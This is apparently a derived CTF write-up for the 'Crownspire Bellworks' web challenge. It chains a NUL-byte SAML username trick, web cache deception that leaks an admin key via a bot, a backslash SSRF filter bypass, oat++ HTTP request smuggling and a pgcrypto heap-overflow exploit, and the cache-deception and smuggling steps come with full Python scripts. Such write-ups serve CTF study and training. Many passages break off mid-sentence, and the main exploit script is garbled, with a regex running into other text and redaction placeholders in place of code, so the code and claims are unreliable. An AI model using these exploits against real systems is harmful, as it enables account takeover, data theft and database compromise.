# Crownspire Bellworks

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7F2553DB2F6B1E13`
> Repository: hackthebox/cyber-apocalypse-ctf-2026
> Original path: web/CrownSpire Bellworks/README.md
> Source: https://github.com/hackthebox/cyber-apocalypse-ctf-2026/blob/9f0a3510866870cff3447ad1a21645c1c911d753/web/CrownSpire%20Bellworks/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `ssrf`
**Platform:** Cyber Apocalypse CTF 2026
**Difficulty:** 

## Description

Crownspire is in its last stand. The lower gates are packed with living soldiers, fresh dead, and bodies still moving under Alyss's command. The prior operation opened the oath-work behind her control, but it needs a citywide voice. Her cultists have already prepared that voice for themselves: the bell tower's next ring, one clean cadence to hold the touched inside the Quiet March. Rin is already in the tower shaft with a brined cord under her coat. Elric found new work hidden under old strike metal. Caldrin has shaped the humanizing breath-key: not a resurrection, but a command-break for those still alive under Alyss's pull and a final rest for the dead already lost. None of that helps if the Bellworks keeps her clean route queued for the emergency ring. Keir can get one borrowed bell-scribe pass into the desk. From there the job is simple and ugly: get standing, make the Keeper's proct

## Concept

The Bellworks is the SAML Service Provider (SP). After login its job is to read the from the Portal's signed assertion and decide our standing. That decision lives in src/apps/registry.js, in the ACS (Assertion Consumer Service) handler: This is standard SAML SP code: validate the signature (handled by @node-saml/passport-saml), then map the NameID's domain to a role. There is no LIKE, no GLOB, no regex, and no custom XML parsing here, and no path from SAML to admin. The most an assertion can grant is clerk (any @vaultrune.valyssar.local subject). Admin (the Keeper) is a separate local operator login, covered in Step 2. The SAML differential is how we reach bell-scribe. So who can mint a @va

## Objective

Reproduce the documented solution for Crownspire Bellworks and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Web application enumeration and source review
- Understanding of SAML SSO (SP/IdP, signed assertions, the trust boundary)
- HTTP caching and web cache deception (cache keys vs path normalization)
- Reasoning about a multi-layer proxy stack (edge, cache, normalizer, apps)
- HTTP/1.1 internals (keep-alive, request framing, Content-Length)
- Basic memory-corruption and heap-exploitation literacy

## Tools

curl, python, pwntools, file, docker

## Phases

### analysis: Mapping the architecture

Everything runs in a single container behind one Traefik edge proxy, which is the only exposed port. Downstream of the edge sit a Varnish HTTP cache and an nginx reverse-proxy and normalizer. The shipped configs (config/traefik/dynamic.yml, config/varnish/default.vcl, config/nginx/nginx.conf) show how requests flow: Traefik forwards everything to the cache; there is no edge IP-ACL. Access to the inner floors is enforced by the application. /admin/account returns 403 to any session that is not ad

Documented artifact:
internet -> Traefik (:8080 edge) -> Varnish (:7100, caches on the LITERAL path)
        -> nginx (:7001, decodes %2f + collapses ..) -> { Bellworks, Service Runner, Verification Portal }

**Expected:** show how requests flow: Traefik forwards everything to the cache; there is no edge IP-ACL.

### analysis: Mapping the architecture (command 2)

Everything runs in a single container behind one Traefik edge proxy, which is the only exposed port. Downstream of the edge sit a Varnish HTTP cache and an nginx reverse-proxy and normalizer. The shipped configs (config/traefik/dynamic.yml, config/varnish/default.vcl, config/nginx/nginx.conf) show how requests flow: Traefik forwards everything to the cache; there is no edge IP-ACL. Access to the inner floors is enforced by the application. /admin/account returns 403 to any session that is not ad

Documented artifact:
# config/traefik/dynamic.yml
http:
  routers:
    web:
      rule: "PathPrefix(`/`)"
      entryPoints: ["web"]
      service: cache
  services:
    cache:
      loadBalancer:
        passHostHeader: false
        servers:
          - url: "http://127.0.0.1:7100"

**Expected:** show how requests flow: Traefik forwards everything to the cache; there is no edge IP-ACL.

### analysis: The differential

The username travels through two parsers that disagree about where a string ends: PHP, SimpleSAMLphp, and SQLite are length-aware (binary-safe). A 0x00 (NUL) byte is just another byte. The sqlauth module looks the user up with a parameterized query (config/ssp/authsources.php): 'query' => 'SELECT username AS uid, display_name AS displayName, password AS pwhash' . ' FROM users WHERE username = :username', So a username containing a NUL is stored, found, and password-verified using its full bytes.

Documented artifact:
stored & validated (PHP/SQLite) : warrant-clerk@vaultrune.valyssar.local\x00x
signed     (libxml2)    : warrant-clerk@vaultrune.valyssar.local

**Expected:** warrant-clerk@vaultrune.valyssar.local\x00x

### analysis: The cache-key vs normalizer differential

The topology puts a Varnish cache and an nginx normalizer downstream of Traefik: These two layers disagree about what a path is: Varnish caches on the literal req.url; it does not normalize. Its misconfiguration is to cache static assets even for logged-in users: config/varnish/default.vcl sub vcl_recv { if (req.method == "GET" && req.url ~ "^/static/") { return (hash); } # cache, even with a Cookie return (pass); } sub vcl_backend_response { if (bereq.url ~ "^/static/") { set beresp.ttl = 60s;

Documented artifact:
Traefik (:8080, forwards everything) -> Varnish (:7100) -> nginx (:7001) -> Bellworks

**Expected:** return (hash); } # cache, even with a Cookie return (pass); } sub vcl_backend_response { if (bereq.

### analysis: The cache-key vs normalizer differential (command 2)

The topology puts a Varnish cache and an nginx normalizer downstream of Traefik: These two layers disagree about what a path is: Varnish caches on the literal req.url; it does not normalize. Its misconfiguration is to cache static assets even for logged-in users: config/varnish/default.vcl sub vcl_recv { if (req.method == "GET" && req.url ~ "^/static/") { return (hash); } # cache, even with a Cookie return (pass); } sub vcl_backend_response { if (bereq.url ~ "^/static/") { set beresp.ttl = 60s;

```bash
/static/.css/..%2f..%2fadmin/account
```

**Expected:** return (hash); } # cache, even with a Cookie return (pass); } sub vcl_backend_response { if (bereq.

### analysis: The confused deputy: the proctor bot

The admin who will fetch our path is the proctor bot (src/apps/bot.py), a supervised service that automates the Keeper's review. It does the following: 1. Logs into the local operator console (/admin/login) with the per-boot ADMIN_PASSWORD from its environment and holds the admin session cookie. 2. Polls the loopback-only review queue (GET /internal/queue, admin-session-gated) for pending bell-scribe references. 3. For each reference, performs one GET through the public edge (127.0.0.1:8080) wit

```python
# src/apps/bot.py  (review())
conn = http.client.HTTPConnection("127.0.0.1", EDGE_PORT, timeout=8)   # EDGE_PORT = 8080
conn.putrequest("GET", ref, skip_accept_encoding=True)                 # path sent VERBATIM
conn.putheader("Cookie", cookie)                                       # admin session
conn.putheader("User-Agent", "bellworks-proctor/1.0")
...
resp.read()   # body drained and discarded, never stored or reflected back to us
```

### exploitation: Exploitation

We never see the sealing key page directly; we make the cache leak it. As a bell-scribe we file a /static-disguised reference, wait for the bot to fetch it (the /appeals row flips to reviewed), then read the same path unauthenticated for a cache HIT and pull data-api-key out of the cached admin page. We reset the operator password with that key and log in. This script is self-contained. It reaches bell-scribe via Step 1, runs the deception with a fresh filename per attempt, and prints the admin

```python
#!/usr/bin/env python3
import re, sys, time, secrets, http.client, urllib.parse, requests
from html.parser import HTMLParser

BASE = "http://TARGET:1337"
HOST, PORT = "TARGET", 1337
NUL_USER, PW = "warrant-clerk@vaultrune.valyssar.local\x00x", "pw1234"   # real 0x00 byte

class LoginForm(HTMLParser):
    def __init__(self): super().__init__(); self.forms = []; self._f = None
    def handle_starttag(self, t, a):
        a = dict(a)
        if t == "form": self._f = {"action": a.get("action", ""), "inputs": {}}
        elif t == "input" and self._f is not None and a.get("name"): self._f["inputs"][a["name"]] = a.get("value", "")
    def handle_endtag(self, t):
        if t == "form" and self._f is not None: self.forms.append(self._f); self._f = None

def get_scribe():                                        # Step 1, inline
    s = requests.Session()
    s.post(f"{BASE}/signup", data={"email": NUL_USER, "displayName": "P", "password": PW})
    loc  = s.get(f"{BASE}/login", allow_redirects=False).headers["location"]
    page = s.get(urllib.parse.urljoin(BASE, loc), allow_redirects=True)
    p = LoginForm(); p.feed(page.text)
    f = next((x for x in p.forms if {"username", "password"} & set(x["inputs"]) or "AuthState" in x["inputs"]), p.forms[0])
    f["inputs"]["username"] = NUL_USER; f["inputs"]["password"] = PW
    post = s.post(urllib.parse.urljoin(page.url, f["action"]), data=f["inputs"], allow_redirects=True)
    saml = re.search(r'name="SAMLResponse" value="([^"]+)"', post.text).group(1)
    rs   = re.search(r'name="RelayState" value="([^"]*)"', post.text)
    acs  = s.post(f"{BASE}/saml/acs", data={"SAMLResponse": saml, "RelayState": rs.group(1) if rs else "/"}, allow_redirects=False)
    return acs.headers["set-cookie"].split(";")[0]

def raw_get(path):                                       # path sent VERBATIM (like curl --path-as-is), no cookie
    c = http.client.HTTPConnection(HOST, PORT, timeout=20)
    c.putrequest("GET", path, skip_accept_encoding=True); c.endheaders()
    r = c.getresponse(); body = r.read().decode("utf-8", "replace"); c.close()
    return body

scribe = get_scribe()
api_key = None
for attempt in range(1, 9):
    ref = f"/static/wcd-{secrets.token_hex(6)}.css/..%2f..%2fadmin/account"   # fresh filename avoids self-poison
    requests.post(f"{BASE}/appeals", headers={"cookie": scribe}, data={"reference": ref})   # bell-scribe only
    for _ in range(20):
        time.sleep(2)
        listing = requests.get(f"{BASE}/appeals", headers={"cookie": scribe}).text
        m = re.search(re.escape(ref) + r'.*?pill \w+">(\w+) cache HIT
            if km: api_key = <REDACTED_SECRET>
            break
    if api_key: <REDACTED_SECRET>
    print(f"[*] attempt {attempt}: cache not populated yet, retrying with a fresh filename")
if not api_key: <REDACTED_SECRET>"[-] failed to leak the sealing key (is the bot running?)")
print("[+] stolen sealing key:", api_key)

newpw = secrets.token_hex(12)
requests.post(f"{BASE}/api/account/reset-password", json={"api_key": api_key, "new_password": newpw})  # resets the keeper passphrase
lr = requests.post(f"{BASE}/admin/login", data={"username": "warden", "password": newpw}, allow_redirects=False)
print("[+] ADMIN session:", lr.headers["set-cookie"].split(";")[0])
```

**Expected:** returns 403, and Varnish caches that 403 under the static-looking key.

### analysis: The one flaw it cannot defend

Look again at the last two lines. The filter validates urlsplit(raw_address).hostname, but requests is then handed the raw address string, and on this stack the two parsers disagree about where the authority ends. It is a parser differential, not a resolution one, so pinning the hostname's IP does nothing: requests connects to a different host literal entirely. The wedge is a backslash: urllib.parse.urlsplit does not treat \ as a delimiter. The whole 127.0.0.1:7200\ becomes userinfo, and by the

**Expected:** http://127.0.0.1:7200\@{target_ip}/../status

### analysis: The oat++ header-name desync

The escape is in oat++'s HTTP/1 header parser (pinned to commit f83d648, which is also current oat++ master HEAD, so the bug is present in the latest oat++). A header whose name contains a space silently ends header parsing. Every header after it, including Content-Length, is dropped. With no Content-Length, oat++ does not consume the POST body. Those bytes stay on the keep-alive socket and are parsed as the next request. If we make the body a complete PUT /records/write request, we have smuggle

```python
# src/apps/courier.py
WITHHELD_HEADERS = {"authorization", "cookie", "host", "content-length",
                    "connection", "transfer-encoding", "te"}

def _withheld(raw_name):
    name = str(raw_name)
    colon = name.find(":")
    if colon != -1: name = name[:colon]
    prefix = name
    for i, ch in enumerate(name):
        if ch  " ")
    return prefix.lower() in WITHHELD_HEADERS or stripped.lower() in WITHHELD_HEADERS
```

### analysis: The oat++ header-name desync (command 2)

The escape is in oat++'s HTTP/1 header parser (pinned to commit f83d648, which is also current oat++ master HEAD, so the bug is present in the latest oat++). A header whose name contains a space silently ends header parsing. Every header after it, including Content-Length, is dropped. With no Content-Length, oat++ does not consume the POST body. Those bytes stay on the keep-alive socket and are parsed as the next request. If we make the body a complete PUT /records/write request, we have smuggle

```python
#!/usr/bin/env python3
import json, base64, requests
BASE  = "http://TARGET:1337"
ADMIN = "registry_session=...   # paste the admin cookie from Step 2"

def smuggled_write(path, content):                      # the smuggled request #2 (a PUT the runner can't issue)
    inner = json.dumps({"path": path, "data": base64.b64encode(content.encode()).decode()})
    return ("PUT /records/write HTTP/1.1\r\nHost: innerward\r\n"
            "Content-Type: application/json\r\n"
            f"Content-Length: {len(inner)}\r\n\r\n" + inner)

r = requests.post(f"{BASE}/admin/courier",
                  headers={"cookie": ADMIN, "content-type": "application/json"},
                  data=json.dumps({
                      "address": r"http://127.0.0.1:7200\@{target_ip}/../status",
                      "headers": {"X -Forwarded": "x"},                       # space in the header NAME
                      "body": smuggled_write("/tmp/bellworks_poc.txt", "AFW proof: the keeper was here\n"),
                  }), allow_redirects=False)
print(f"[+] runner (POST /status) -> {r.status_code}\n{r.text.strip()}")
```

### flag_recovery: Why we still cannot just read the flag

The role model is tight (config/entrypoint.sh): The TCP route reaches Postgres from 127.0.0.1, so pg_hba.conf allows only ctf_user@ctfdb over TCP from loopback and rejects every other host login. The local UNIX socket uses peer auth, so even on-box code execution as a service user cannot run psql -U postgres. And ctf_user is non-super with no dangerous grants: no COPY FROM PROGRAM, no superuser. The bootstrap superuser is unreachable by design. Stage 6 is mandatory. Fix: never let a fronted serv

Documented artifact:
local   all     all                       peer
host    ctfdb   ctf_user  127.0.0.1/32    trust
host    all     all       127.0.0.1/32    reject
host    all     all       ::1/128         reject

### analysis: Vulnerability Analysis

ctf_user can call pgcrypto. CVE-2026-2005 is a heap buffer overflow in pgp_parse_pubenc_sesskey: RSA-decrypted session-key plaintext (up to 242 bytes) is memcpy'd into a 32-byte buffer, which overflows the adjacent MBuf descriptor structures. By corrupting those descriptors, the decryption pipeline itself becomes a leak, arbitrary-read, and arbitrary-write engine, with no shellcode and no ROP. The exploit (solver/poc.py) chains three steps: 1. Leak. A crafted PGP message corrupts the destination

```python
#!/usr/bin/env python3
import sys
sys.path.insert(0, "solver")          # solver/poc.py is the exploit; only mcxt_methods + CurrentUserId are read
import poc
conn = {"host": "TARGET", "port": 1337, "dbname": "ctfdb", "user": "ctf_user", "password": ""}
poc.run_exploit(poc.generate_rsa_keypair(3072), conn, "postgres.debug", "/readflag")
```

## Source

- Repository: `hackthebox/cyber-apocalypse-ctf-2026`
- Path: `web/CrownSpire Bellworks/README.md`
- Commit: `9f0a3510866870cff3447ad1a21645c1c911d753`
- URL: https://github.com/hackthebox/cyber-apocalypse-ctf-2026/blob/9f0a3510866870cff3447ad1a21645c1c911d753/web/CrownSpire%20Bellworks/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
